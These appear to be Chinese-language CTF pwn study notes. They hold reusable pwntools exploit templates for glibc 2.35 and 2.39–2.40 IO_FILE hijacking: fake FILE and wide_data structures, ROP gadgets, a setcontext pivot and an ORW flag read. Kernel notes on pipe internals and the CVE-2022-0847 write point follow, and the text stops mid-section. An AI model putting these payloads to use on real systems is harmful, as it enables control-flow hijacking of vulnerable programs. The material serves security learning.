#### 版本 : 2.35

源码：

```c
_IO_flush_all_lockp (int do_lock)
{
  int result = 0;
  FILE *fp;

#ifdef _IO_MTSAFE_IO
  _IO_cleanup_region_start_noarg (flush_cleanup);
  _IO_lock_lock (list_all_lock);
#endif

  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
    {
      run_fp = fp;
      if (do_lock)
	_IO_flockfile (fp);

      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
	   || (_IO_vtable_offset (fp) == 0
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)
	result = EOF;

      if (do_lock)
	_IO_funlockfile (fp);
      run_fp = NULL;
    }

#ifdef _IO_MTSAFE_IO
  _IO_lock_unlock (list_all_lock);
  _IO_cleanup_region_end (0);
#endif

  return result;
}

```

要触发 `_IO_OVERFLOW` ，也就是 `call [vtable+0x18]` ，需要满足 `_mode <=0  && fp->_IO_write_ptr > fp->_IO_write_base` 

将地址劫持为 `_IO_wfile_overflow`

```c
_IO_wfile_overflow (FILE *f, wint_t wch)
{
  if (f->_flags & _IO_NO_WRITES) /* SET ERROR */
    {
      f->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0)
    {
      /* Allocate a buffer if needed. */
      if (f->_wide_data->_IO_write_base == 0)
	{
	  _IO_wdoallocbuf (f);
	  _IO_free_wbackup_area (f);
	  _IO_wsetg (f, f->_wide_data->_IO_buf_base,
		     f->_wide_data->_IO_buf_base, f->_wide_data->_IO_buf_base);

	  if (f->_IO_write_base == NULL)
	    {
	      _IO_doallocbuf (f);
	      _IO_setg (f, f->_IO_buf_base, f->_IO_buf_base, f->_IO_buf_base);
	    }
	}
      else
	{
	  /* Otherwise must be currently reading.  If _IO_read_ptr
	     (and hence also _IO_read_end) is at the buffer end,
	     logically slide the buffer forwards one block (by setting
	     the read pointers to all point at the beginning of the
	     block).  This makes room for subsequent output.
	     Otherwise, set the read pointers to _IO_read_end (leaving
	     that alone, so it can continue to correspond to the
	     external position). */
	  if (f->_wide_data->_IO_read_ptr == f->_wide_data->_IO_buf_end)
	    {
	      f->_IO_read_end = f->_IO_read_ptr = f->_IO_buf_base;
	      f->_wide_data->_IO_read_end = f->_wide_data->_IO_read_ptr =
		f->_wide_data->_IO_buf_base;
	    }
	}
      f->_wide_data->_IO_write_ptr = f->_wide_data->_IO_read_ptr;
      f->_wide_data->_IO_write_base = f->_wide_data->_IO_write_ptr;
      f->_wide_data->_IO_write_end = f->_wide_data->_IO_buf_end;
      f->_wide_data->_IO_read_base = f->_wide_data->_IO_read_ptr =
	f->_wide_data->_IO_read_end;

      f->_IO_write_ptr = f->_IO_read_ptr;
      f->_IO_write_base = f->_IO_write_ptr;
      f->_IO_write_end = f->_IO_buf_end;
      f->_IO_read_base = f->_IO_read_ptr = f->_IO_read_end;

      f->_flags |= _IO_CURRENTLY_PUTTING;
      if (f->_flags & (_IO_LINE_BUF | _IO_UNBUFFERED))
	f->_wide_data->_IO_write_end = f->_wide_data->_IO_write_ptr;
    }
  if (wch == WEOF)
    return _IO_do_flush (f);
  if (f->_wide_data->_IO_write_ptr == f->_wide_data->_IO_buf_end)
    /* Buffer is really full */
    if (_IO_do_flush (f) == EOF)
      return WEOF;
  *f->_wide_data->_IO_write_ptr++ = wch;
  if ((f->_flags & _IO_UNBUFFERED)
      || ((f->_flags & _IO_LINE_BUF) && wch == L'\n'))
    if (_IO_do_flush (f) == EOF)
      return WEOF;
  return wch;
}
```

需要满足`fp->_flags & _IO_NO_WRITES == 0`，`(f->_flags & _IO_CURRENTLY_PUTTING) == 0` ，`f->_wide_data->_IO_write_base == 0` ，才能触发 `_IO_wdoallocbuf`

```c
_IO_wdoallocbuf (FILE *fp)
{
  if (fp->_wide_data->_IO_buf_base)
    return;
  if (!(fp->_flags & _IO_UNBUFFERED))
    if ((wint_t)_IO_WDOALLOCATE (fp) != WEOF)
      return;
  _IO_wsetb (fp, fp->_wide_data->_shortbuf,
		     fp->_wide_data->_shortbuf + 1, 0);
}
```

需要 `fp->_wide_data->_IO_buf_base == 0`，`fp->_flags & _IO_UNBUFFERED == 0`



需要满足的条件：

-  `_mode <=0  && fp->_IO_write_ptr > fp->_IO_write_base`
- `fp->_flags & _IO_NO_WRITES == 0`，`(f->_flags & _IO_CURRENTLY_PUTTING) == 0` ，`f->_wide_data->_IO_write_base == 0` 
-  `fp->_wide_data->_IO_buf_base == 0`，`fp->_flags & _IO_UNBUFFERED == 0`

**板子**

```python
read_addr = libc_addr + libc.sym['read']
write_addr = libc_addr + libc.sym['write']
close_addr = libc_addr + libc.sym['close']
setcontext_addr = libc_addr + libc.sym['setcontext']
pop_rdi = libc_addr + 0x000000000002a3e5

pop_rsi = libc_addr + 0x000000000002be51

pop_rdx_r12 = libc_addr + 0x000000000011f2e7
pop_rax = libc_addr +0x0000000000045eb0
syscall = libc_addr + 0x0000000000091316
retn = libc_addr + 0x00000000000f7493

orw = flat([pop_rdi,0,close_addr])
orw += flat([pop_rdi,ropchain_addr,pop_rsi,0,pop_rdx_r12,0,0,pop_rax,2,syscall])
orw += flat([pop_rdi,0,pop_rsi,fake_IO_addr,pop_rdx_r12,0x50,0,read_addr])
orw += flat([pop_rdi,1,write_addr])


ropchain = b'flag\x00\x00\x00\x00'
ropchain += p64(0)
ropchain += p64(0)
ropchain = ropchain.ljust(0x68,b'\x00')
ropchain += p64(setcontext_addr + 61)
ropchain += orw


fake_vtable_addr = libc_addr + 0x216f40        #_IO_wfile_jumps/_IO_wfile_jumps_mmap/_IO_wfile_jumps_maybe_mmap
wide_data_addr = heap_addr+0x3b0
ROPchain_addr = heap_addr + 0x960
fake_IO_addr = heap_addr + 0x2d0
orw_addr = ROPchain_addr+0x70

IO_FILE_plus = p64(0)               #_flags         
IO_FILE_plus += p64(0)              #_IO_read_ptr
IO_FILE_plus += p64(0)              #_IO_read_end
IO_FILE_plus += p64(0)              #_IO_read_base
IO_FILE_plus += p64(0)              #_IO_write_base
IO_FILE_plus += p64(1)              #_IO_write_ptr
IO_FILE_plus += p64(0)              #_IO_write_end
IO_FILE_plus += p64(0)              #_IO_buf_base
IO_FILE_plus += p64(0)              #_IO_buf_end
IO_FILE_plus += p64(0)              #_IO_save_base
IO_FILE_plus += p64(0)              #_IO_backup_base
IO_FILE_plus += p64(0)              #_IO_save_end
IO_FILE_plus += p64(0)              #_markers
IO_FILE_plus += p64(0)              #_chain
IO_FILE_plus += p64(0)              #_fileno 无 _flags2
IO_FILE_plus += p64(0)              #_old_offset
IO_FILE_plus += p32(0)              #_cur_column
IO_FILE_plus += p32(0)              #_vtable_offset + _shortbuf
IO_FILE_plus += p64(0)              #_lock
IO_FILE_plus += p64(0)              #_offset
IO_FILE_plus += p64(0)              #_codecvt
IO_FILE_plus += p64(wide_data_addr)              #_wide_data
IO_FILE_plus += p64(0)              #_freeres_list
IO_FILE_plus += p64(0)              #_freeres_buf
IO_FILE_plus += p64(0)              #__pad5
IO_FILE_plus += p64(0)              #_mode
IO_FILE_plus += p64(0) + p64(0)             #_unused2
IO_FILE_plus += p64(fake_vtable_addr)              #vtable

wide_data = p64(0)                  #_IO_read_ptr
wide_data += p64(0)                 #_IO_read_end
wide_data += p64(0)                 #_IO_read_base
wide_data += p64(0)                 #_IO_write_base
wide_data += p64(0)                 #_IO_write_ptr
wide_data += p64(0)                 #_IO_write_end
wide_data += p64(0)                 #_IO_buf_base
wide_data += p64(0)                 #_IO_buf_end
wide_data += p64(0)                 #_IO_save_base
wide_data += p64(0)                 #_IO_backup_base
wide_data += p64(0)                 #_IO_save_end
wide_data += p64(0)                 #_IO_state.__count
wide_data += p64(0)                 #_IO_last_state.__count
wide_data += p64(0)                 #_codecvt.__cd_in.step
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__outbuf
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__outbufend
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__flags
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__internal_use
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__statep
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__state.__count
wide_data += p64(orw_addr)                 #_codecvt.__cd_out.step
wide_data += p64(retn)                 #_codecvt.__cd_out.step_data.__outbuf
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__outbufend
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__flags
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__internal_use
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__statep
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__state.__count
wide_data += p64(0)                 #_shortbuf
wide_data += p64(ROPchain_addr)                 #_wide_vtable

IO_FILE_plus += wide_data
```









#### 版本 : 2.39 ~ 2.40

2.39对于这条io利用链基本没有什么变化。但是加了一个对 `fp->_lock` 的检测，需要 `fp->_lock` 可写

![image-20250918102208470](E:\PWN\assets\image-20250918102208470.png)

需要满足的条件：

-  `_mode <=0  && fp->_IO_write_ptr > fp->_IO_write_base`
- `fp->_flags & _IO_NO_WRITES == 0`，`(f->_flags & _IO_CURRENTLY_PUTTING) == 0` ，`f->_wide_data->_IO_write_base == 0` 
- `fp->_lock` 可写 
-  `fp->_wide_data->_IO_buf_base == 0`，`fp->_flags & _IO_UNBUFFERED == 0`



因为 2.39 的 glibc 的 setcontext 是用 rdx 来对寄存器赋值，而我们只能控制 rax ，rbx，rdi

![image-20250918103236288](E:\PWN\assets\image-20250918103236288.png)

所以可以通过其他方法，将 rax，rbx，rdx 赋值给 rdx，然后再跳转到 setcontext，从而劫持执行流

gadget:

```c
mov rdx, rax; call qword ptr [rbx + 0x28];  #print_header+74
```

而 rbx + 0x28 正好是 `fp->_IO_write_ptr` ，在前面我们需要满足 ` fp->_IO_write_ptr > fp->_IO_write_base`，所以我们只需要将  `fp->_IO_write_ptr`  赋值为 `setcontext + 61`即可。但是2.39中没有直接的 `pop rdx ;ret`，所以可以找到间接的即可

**板子：**

```python
read_addr = libc_addr + libc.sym['read']
write_addr = libc_addr + libc.sym['write']
close_addr = libc_addr + libc.sym['close']
setcontext_addr = libc_addr + libc.sym['setcontext']
pop_rdi = libc_addr + 0x000000000010f75b

pop_rsi = libc_addr + 0x0000000000110a4d

pop_rcx = libc_addr + 0x000000000010e243
pop_rdx_or_rcx = libc_addr + 0xab891  #pop rdx; or byte ptr [rcx - 0xa], al; ret; 
pop_rax = libc_addr +0x00000000000dd237
syscall = libc_addr + 0x0000000000098fa6
retn = libc_addr + 0x000000000002882f

orw = flat([pop_rdi,0,close_addr])
orw += flat([pop_rdi,ropchain_addr,pop_rsi,0,pop_rcx,heap_addr+0xb30,pop_rdx_or_rcx,0,pop_rax,2,syscall])
orw += flat([pop_rdi,0,pop_rsi,fake_IO_addr,pop_rcx,heap_addr+0xb30,pop_rdx_or_rcx,0x50,read_addr])
orw += flat([pop_rdi,1,write_addr])


magic_gadget = libc_addr + 0x13111a #print_header+74: mov rdx, rax; call qword ptr [rbx + 0x28]; 
#magic_gadget = libc_addr + libc.sym['print_header'] + 74



fake_vtable_addr = libc_addr + libc.sym['_IO_wfile_jumps']        #_IO_wfile_jumps/_IO_wfile_jumps_mmap/_IO_wfile_jumps_maybe_mmap
wide_data_addr = heap_addr+0x3b0
ROPchain_addr = heap_addr + 0x960
fake_IO_addr = heap_addr + 0x2d0
orw_addr = ROPchain_addr+0xb0
write_able_addr = heap_addr + 0xb30

ropchain = b'flag\x00\x00\x00\x00'
ropchain += p64(0)
ropchain += p64(0)
ropchain = ropchain.ljust(0x68,b'\x00')
ropchain += p64(magic_gadget)
ropchain = ropchain.ljust(0x78,b'\x00')
ropchain += p64(orw_addr)
ropchain = ropchain.ljust(0xa0,b'\x00')
ropchain += p64(orw_addr)
ropchain += orw

IO_FILE_plus = p64(0)               #_flags         
IO_FILE_plus += p64(0)              #_IO_read_ptr
IO_FILE_plus += p64(0)              #_IO_read_end
IO_FILE_plus += p64(0)              #_IO_read_base
IO_FILE_plus += p64(0)              #_IO_write_base
IO_FILE_plus += p64(setcontext_addr + 61)              #_IO_write_ptr
IO_FILE_plus += p64(0)              #_IO_write_end
IO_FILE_plus += p64(0)              #_IO_buf_base
IO_FILE_plus += p64(0)              #_IO_buf_end
IO_FILE_plus += p64(0)              #_IO_save_base
IO_FILE_plus += p64(0)              #_IO_backup_base
IO_FILE_plus += p64(0)              #_IO_save_end
IO_FILE_plus += p64(0)              #_markers
IO_FILE_plus += p64(0)              #_chain
IO_FILE_plus += p64(0)              #_fileno 无 _flags2
IO_FILE_plus += p64(0)              #_old_offset
IO_FILE_plus += p32(0)              #_cur_column
IO_FILE_plus += p32(0)              #_vtable_offset + _shortbuf
IO_FILE_plus += p64(write_able_addr)              #_lock
IO_FILE_plus += p64(0)              #_offset
IO_FILE_plus += p64(0)              #_codecvt
IO_FILE_plus += p64(wide_data_addr)              #_wide_data
IO_FILE_plus += p64(0)              #_freeres_list
IO_FILE_plus += p64(0)              #_freeres_buf
IO_FILE_plus += p64(0)              #__pad5
IO_FILE_plus += p64(0)              #_mode
IO_FILE_plus += p64(0) + p64(0)             #_unused2
IO_FILE_plus += p64(fake_vtable_addr)              #vtable

wide_data = p64(0)                  #_IO_read_ptr
wide_data += p64(0)                 #_IO_read_end
wide_data += p64(0)                 #_IO_read_base
wide_data += p64(0)                 #_IO_write_base
wide_data += p64(0)                 #_IO_write_ptr
wide_data += p64(0)                 #_IO_write_end
wide_data += p64(0)                 #_IO_buf_base
wide_data += p64(0)                 #_IO_buf_end
wide_data += p64(0)                 #_IO_save_base
wide_data += p64(0)                 #_IO_backup_base
wide_data += p64(0)                 #_IO_save_end
wide_data += p64(0)                 #_IO_state.__count
wide_data += p64(0)                 #_IO_last_state.__count
wide_data += p64(0)                 #_codecvt.__cd_in.step
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__outbuf
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__outbufend
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__flags
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__internal_use
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__statep
wide_data += p64(0)                 #_codecvt.__cd_in.step_data.__state.__count
wide_data += p64(0)                 #_codecvt.__cd_out.step
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__outbuf
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__outbufend
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__flags
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__internal_use
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__statep
wide_data += p64(0)                 #_codecvt.__cd_out.step_data.__state.__count
wide_data += p64(0)                 #_shortbuf
wide_data += p64(ROPchain_addr)                 #_wide_vtable

IO_FILE_plus += wide_data
```





### environ

environ似乎在高版本无法使用，因为`environ` 被迁移到 ld 上了，只能强行爆破，但是貌似成功率不高





## house of stdout(无show泄露地址)

[SCTF 2026 Writeup - 星盟安全团队](https://blog.xmcve.com/2026/06/15/SCTF2026-Writeup/#title-10) heapmage



**House of stdout 局部覆写泄漏**

关键机制：当 tcache 该尺寸为空、smallbin 里还有块时，下一次同尺寸 malloc 触发 **tcache stashing**——glibc 把 smallbin 剩余块批量搬进 tcache，搬运过程会写 `bck->fd`、`bin->bk` 等。若能让其中一个 `bk` 指向 stdout chunk，就能把它 stash 进 tcache，从而被后续 malloc 分配出来、被我们 edit。





# kernel

## 内核编译

先到 [kernel源码](https://cdn.kernel.org/pub/linux/kernel/) 这个网站下载源码

```shell
tar -zxvf linux-6.2.11.tar.gz
```

然后直接下面代码进行配置配置：

```shell
make menuconfig
```

- Kernel hacking —> Kernel debugging
- Kernel hacking —> Compile-time checks and compiler options —> Debug information (Generate DWARF Version 5 debuginfo)
- Kernel hacking —> Generic Kernel Debugging Instruments –> KGDB: kernel debugger
- kernel hacking —> Compile the kernel with frame pointers

```shell
make -j$(nproc) bzImage
```

会生成一个vmlinux在当前目录





## Knowledge

### 内存分配

GFP_KERNEL ： 0xcc0

GFP_ACCOUNT：0x100000







### 内存搜索

内存中存在一个 `vmemmap_base` 上面有一个 page 结构体数组，能通过这去对 `kernel` 内地址进行搜索，在第 0x9d 的page 上存着 `startup_64` 的 `.text` 段地址能泄露 `kernel_base`



### flag

```c
_GFP_ACCOUNT 0x400000u
__GFP_RECLAIM ((__force gfp_t)(___GFP_DIRECT_RECLAIM|___GFP_KSWAPD_RECLAIM))   0xc00
__GFP_IO		0x40u
__GFP_FS		0x80u
GFP_KERNEL	(__GFP_RECLAIM | __GFP_IO | __GFP_FS)      0xcc0
GFP_KERNEL_ACCOUNT (GFP_KERNEL | __GFP_ACCOUNT)  0x400cc0 
    
```







### pipe

[【CVE.0x06】CVE-2022-0847 漏洞分析及利用 - arttnba3's blog](https://arttnba3.cn/2022/03/12/CVE-0X06-CVE-2022-0847/)



管道的本质是创建了一个 **虚拟的 inode** （即创建了一个虚拟文件节点）来表示的，其中在节点上存放管道信息的是一个 `pipe_inode_info` 结构体（`inode->i_pipe`），其中包含了一个管道的所有信息



当创建一个管道时，内核会创建一个 VFS inode，一个 `pipe_inode_info` 结构体，两个文件描述符（代表着管道的两端），一个 `pipe_buffer` 结构体数组，下图时一张叙述管道原理的经典图例：

![img](E:\PWN\assets\yTX7aREhPwsJIbM.png)





用来表示管道中数据的是一个 `pipe_buffer` 结构体数组，单个 `pipe_buffer` 结构体用来表示**管道中单张内存页的数据：**

```c
/**
 *	struct pipe_buffer - a linux kernel pipe buffer
 *	@page: 管道缓冲区中存放了数据的页框
 *	@offset: 在 @page 中数据的偏移
 *	@len: 在 @page 中数据的长度
 *	@ops: 该 buffer 的函数表， 参见 @pipe_buf_operations.
 *	@flags: 管道缓冲区的标志位，参见上面
 *	@private: 函数表的私有数据
 **/
struct pipe_buffer {
	struct page *page;
	unsigned int offset, len;
	const struct pipe_buf_operations *ops;
	unsigned int flags;
	unsigned long private;
};
```

管道形成的核心结构如下图所示

![img](E:\PWN\assets\cyUY4fmwHr5I6ts.png)





管道的本体是一个 `pipe_inode_info` 结构体，其管理 `pipe_buffer` 数组的方式**本质上是一个循环队列**，其 head 成员表示队列头的 idx，tail 成员标识队列尾的 idx，**头进尾出**

```c
/**
 *	struct pipe_inode_info - a linux kernel pipe
 *	@mutex: 保护一切的互斥锁
 *	@rd_wait: 空管道中读者的等待点
 *	@wr_wait: 满管道中写者的等待点
 *	@head: 缓冲区的生产点
 *	@tail: 缓冲区的消费点
 *	@note_loss: 下一次 read() 应当插入一个 data-lost 消息
 *	@max_usage: 在环中使用的 slots 的最大数量
 *	@ring_size: 缓冲区的总数 (应当为 2 的幂次)
 *	@nr_accounted: The amount this pipe accounts for in user->pipe_bufs
 *	@tmp_page: 缓存的已释放的页面
 *	@readers: 管道中现有的读者数量
 *	@writers: 管道中现有的写者数量
 *	@files: 引用了该管道的 file 结构体数量 (protected by ->i_lock)
 *	@r_counter: 读者计数器
 *	@w_counter: 写者计数器
 *	@fasync_readers: reader side fasync
 *	@fasync_writers: writer side fasync
 *	@bufs: 管道缓冲区循环数组
 *	@user: 创建该管道的用户
 *	@watch_queue: If this pipe is a watch_queue, this is the stuff for that
 **/
struct pipe_inode_info {
	struct mutex mutex;
	wait_queue_head_t rd_wait, wr_wait;
	unsigned int head;
	unsigned int tail;
	unsigned int max_usage;
	unsigned int ring_size;
#ifdef CONFIG_WATCH_QUEUE
	bool note_loss;
#endif
	unsigned int nr_accounted;
	unsigned int readers;
	unsigned int writers;
	unsigned int files;
	unsigned int r_counter;
	unsigned int w_counter;
	struct page *tmp_page;
	struct fasync_struct *fasync_readers;
	struct fasync_struct *fasync_writers;
	struct pipe_buffer *bufs;
	struct user_struct *user;
#ifdef CONFIG_WATCH_QUEUE
	struct watch_queue *watch_queue;
#endif
};
```



#### 管道函数表：

pipe 系统调用的源码中，有如下调用链：

```ISBL
do_pipe2()
	__do_pipe_flags()
		create_pipe_files()
			alloc_file_pseudo()
```

在创建管道文件的函数 `create_pipe_files()` 中，传入 `alloc_file_pseudo()` 的函数表为 `pipefifo_fops`，这便是管道相关操作的函数表

```c
int create_pipe_files(struct file **res, int flags)
{
	//...

	f = alloc_file_pseudo(inode, pipe_mnt, "",
				O_WRONLY | (flags & (O_NONBLOCK | O_DIRECT)),
				&pipefifo_fops);
    
    //...
```

该函数表中定义了我们对管道的相关操作会调用到的函数

```c
const struct file_operations pipefifo_fops = {
	.open		= fifo_open,
	.llseek		= no_llseek,
	.read_iter	= pipe_read,
	.write_iter	= pipe_write,
	.poll		= pipe_poll,
	.unlocked_ioctl	= pipe_ioctl,
	.release	= pipe_release,
	.fasync		= pipe_fasync,
	.splice_write	= iter_file_splice_write,
};
```





#### 管道的写入过程

查表 `pipefifo_fops` 可知当我们想管道写入数据时，最终会调用到 `pipe_write` 函数，大概流程如下：

- 若管道非空且上一个 buf 未满，则先尝试向上一个被写入的 buffer 写入数据（若该 buffer 设置了 `PIPE_BUF_FLAG_CAN_MERGE` 标志位）
- 接下来对新的 buffer 进行数据写入，若没有 `PIPE_BUF_FLAG_CAN_MERGE` 标志位则分配新页面后写入
- 循环第二步直到完成写入，若管道满了则会尝试唤醒读者让管道腾出空间



`PIPE_BUF_FLAG_CAN_MERGE` **用以标识一个 pipe_buffer 是否已经分配了可以写入的空间**，在大循环中若对应 pipe_buffer 没有设置该 flag （刚被初始化），则会**新分配一个页面供写入，并设置该标志位**

```c
static ssize_t
pipe_write(struct kiocb *iocb, struct iov_iter *from)
{
	struct file *filp = iocb->ki_filp;
	struct pipe_inode_info *pipe = filp->private_data;
	unsigned int head;
	ssize_t ret = 0;
	size_t total_len = iov_iter_count(from);
	ssize_t chars;
	bool was_empty = false;
	bool wake_next_writer = false;

	/* Null write succeeds. */
	if (unlikely(total_len == 0))
		return 0;

	__pipe_lock(pipe);

	if (!pipe->readers) {	// 管道没有读者，返回
		send_sig(SIGPIPE, current, 0);
		ret = -EPIPE;
		goto out;
	}

#ifdef CONFIG_WATCH_QUEUE
	if (pipe->watch_queue) {
		ret = -EXDEV;
		goto out;
	}
#endif

	/*
	 * 若管道非空，我们尝试将新数据合并到最后一个buffer 中
	 *
	 * 这自然会合并小的写操作，但其也会对
	 * 跨越多个页框的大的写操作的剩余写入操作
	 * 进行页面对齐
	 * （译注：大概就是先尝试把数据写到管道的最后一个buffer（如果对应 page 没写满的话））
	 */
	head = pipe->head;	// 获取队列头
	was_empty = pipe_empty(head, pipe->tail); // head == tail
	chars = total_len & (PAGE_SIZE-1);
	if (chars && !was_empty) {	// 管道非空，且上一个 buf 没写满
		unsigned int mask = pipe->ring_size - 1;
		struct pipe_buffer *buf = &pipe->bufs[(head - 1) & mask]; // 找到上一个 buf
		int offset = buf->offset + buf->len;

        /*
         * 设置了PIPE_BUF_FLAG_CAN_MERGE标志位，
         * 说明该 buffer 可用于直接写入，
         * 直接把数据拷贝进去后就返回
         */
        // 注：这是漏洞利用的写入点
		if ((buf->flags & PIPE_BUF_FLAG_CAN_MERGE) &&	
		    offset + chars <= PAGE_SIZE) {
			ret = pipe_buf_confirm(pipe, buf);
			if (ret)
				goto out;

			ret = copy_page_from_iter(buf->page, offset, chars, from);
			if (unlikely(ret < chars)) {
				ret = -EFAULT;
				goto out;
			}

			buf->len += ret;
			if (!iov_iter_count(from))
				goto out;
		}
	}

    // 写满 last buffer 对应数据后，接下来将剩余数据写到往后的 buffer 中
	for (;;) {
		if (!pipe->readers) {	// 没有读者，返回
			send_sig(SIGPIPE, current, 0);
			if (!ret)
				ret = -EPIPE;
			break;
		}

		head = pipe->head;
		if (!pipe_full(head, pipe->tail, pipe->max_usage)) { // 管道没满，正常写入
			unsigned int mask = pipe->ring_size - 1;
			struct pipe_buffer *buf = &pipe->bufs[head & mask];
			struct page *page = pipe->tmp_page;
			int copied;

			if (!page) {	// 没有预先准备page，分配一个新的
				page = alloc_page(GFP_HIGHUSER | __GFP_ACCOUNT);
				if (unlikely(!page)) {
					ret = ret ? : -ENOMEM;
					break;
				}
				pipe->tmp_page = page;
			}

			/* 提前在环中分配一个 slot，并附加一个空 buffer。
			 * 若我们出错或未能使用它，
			 * 它会被读者所使用，
			 * 亦或是保留在这里等待下一次写入。
			 */
			spin_lock_irq(&pipe->rd_wait.lock);

			head = pipe->head;
			if (pipe_full(head, pipe->tail, pipe->max_usage)) {	// 管道满了，开启下一次循环
				spin_unlock_irq(&pipe->rd_wait.lock);
				continue;
			}

			pipe->head = head + 1;
			spin_unlock_irq(&pipe->rd_wait.lock);

			/* 将其插入 buffer array 中 */
			buf = &pipe->bufs[head & mask];
			buf->page = page;
			buf->ops = &anon_pipe_buf_ops;
			buf->offset = 0;
			buf->len = 0;
			if (is_packetized(filp))	// 设置 buffer 的 flag，若设置了 O_DIRECT 则为 PACKET
				buf->flags = PIPE_BUF_FLAG_PACKET;
			else
				buf->flags = PIPE_BUF_FLAG_CAN_MERGE;
			pipe->tmp_page = NULL;

			copied = copy_page_from_iter(page, 0, PAGE_SIZE, from);	// 将数据拷贝到 buffer 对应 page 上
			if (unlikely(copied < PAGE_SIZE && iov_iter_count(from))) {
				if (!ret)
					ret = -EFAULT;
				break;
			}
			ret += copied;
			buf->offset = 0;
			buf->len = copied;

			if (!iov_iter_count(from))	// 读完数据了，退出循环
				break;
		}

		if (!pipe_full(head, pipe->tail, pipe->max_usage))	// 管道没满，继续下一次循环
			continue;

		/* 等待缓冲区空间可用. */
        // 管道满了，等他变空
		if (filp->f_flags & O_NONBLOCK) {
			if (!ret)
				ret = -EAGAIN;
			break;
		}
		if (signal_pending(current)) {
			if (!ret)
				ret = -ERESTARTSYS;
			break;
		}

		/*
		 * 我们将释放管道的锁，等待（有）更多的空间。
		 * 若有必要我们将唤醒任意读者，在等待后我们需要重新检查
		 * 在我们释放锁后管道是否变空了
		 */
		__pipe_unlock(pipe);
		if (was_empty)
			wake_up_interruptible_sync_poll(&pipe->rd_wait, EPOLLIN | EPOLLRDNORM);
		kill_fasync(&pipe->fasync_readers, SIGIO, POLL_IN);
		wait_event_interruptible_exclusive(pipe->wr_wait, pipe_writable(pipe));
		__pipe_lock(pipe);
		was_empty = pipe_empty(pipe->head, pipe->tail);
		wake_next_writer = true;
	}
out:
	if (pipe_full(pipe->head, pipe->tail, pipe->max_usage))
		wake_next_writer = false;
	__pipe_unlock(pipe);

	/*
	 * 若我们进行了一次唤醒事件，我们做一个“同步”唤醒，
	 * 因为相比起让数据仍旧等待，我们想要让读者去尽快
	 * 处理事情
	 *
	 * 尤其是，这对小的写操作重要，这是因为（例如）GNU 让
	 * jobserver 使用小的写操作来唤醒等待的工作
	 *
	 * Epoll 则没有意义地想要一个唤醒，
	 * 无论管道是否已经空了
	 */
	if (was_empty || pipe->poll_usage)
		wake_up_interruptible_sync_poll(&pipe->rd_wait, EPOLLIN | EPOLLRDNORM);
	kill_fasync(&pipe->fasync_readers, SIGIO, POLL_IN);
	if (wake_next_writer)
		wake_up_interruptible_sync_poll(&pipe->wr_wait, EPOLLOUT | EPOLLWRNORM);
	if (ret > 0 && sb_start_write_trylock(file_inode(filp)->i_sb)) {
		int err = file_update_time(filp);
		if (err)
			ret = err;
		sb_end_write(file_inode(filp)->i_sb);
	}
	return ret;
}
```

这里可以总结：对于一个刚刚建立的管道，其 buffer 数组其实并没有分配对应的页面空间，也没有设置标志位；在我们向管道内写入数据时会通过 buddy system 为对应 buffer 分配新的页框，**并设置 PIPE_BUF_FLAG_CAN_MERGE 标志位，标志该 buffer 可以进行写入；** 而当我们从管道中读出数据后，纵使一个 buffer 对应的 page 上的数据被读完了，我们也不会释放该 page，而可以直接投入到下一次使用中，**因此会保留 PIPE_BUF_FLAG_CAN_MERGE 标志位**













### 结构体

#### pipe_buffer初识

`pipe_buffer` 来自于 `kmalloc-cg-1k` ，其会请求 order-2 的页面。也就是说每次pipe_buffer的分配都会申请一个0x400的堆块，并且分配一个2页的页面。其分配的实质其实是单次分配 `pipe_bufs` 个 `pipe_buffer` 结构体，因此我们可以控制pipe_bufs的个数去控制每次申请的堆块大小

```c
struct pipe_buffer {
        struct page *              page;                 /*     0     8 */
        unsigned int               offset;               /*     8     4 */
        unsigned int               len;                  /*    12     4 */
        const struct pipe_buf_operations  * ops;         /*    16     8 */
        unsigned int               flags;                /*    24     4 */

        /* XXX 4 bytes hole, try to pack */

        long unsigned int          private;              /*    32     8 */

        /* size: 40, cachelines: 1, members: 6 */
        /* sum members: 36, holes: 1, sum holes: 4 */
        /* last cacheline: 40 bytes */
};
```

在pipe_buffer系统调用中提供了 `F_SETPIPE_SZ` **让我们可以重新分配 pipe_buffer 并指定其数量**：

```c
long pipe_fcntl(struct file *file, unsigned int cmd, unsigned long arg)
{
	struct pipe_inode_info *pipe;
	long ret;

	pipe = get_pipe_info(file, false);
	if (!pipe)
		return -EBADF;

	__pipe_lock(pipe);

	switch (cmd) {
	case F_SETPIPE_SZ:
		ret = pipe_set_size(pipe, arg);
//...

static long pipe_set_size(struct pipe_inode_info *pipe, unsigned long arg)
{
	//...

	ret = pipe_resize_ring(pipe, nr_slots);

//...

int pipe_resize_ring(struct pipe_inode_info *pipe, unsigned int nr_slots)
{
	struct pipe_buffer *bufs;
	unsigned int head, tail, mask, n;

	bufs = kcalloc(nr_slots, sizeof(*bufs),
		       GFP_KERNEL_ACCOUNT | __GFP_NOWARN);
```



#### msg_msg初识

在 Linux kernel 中有着一组 system V 消息队列相关的系统调用：

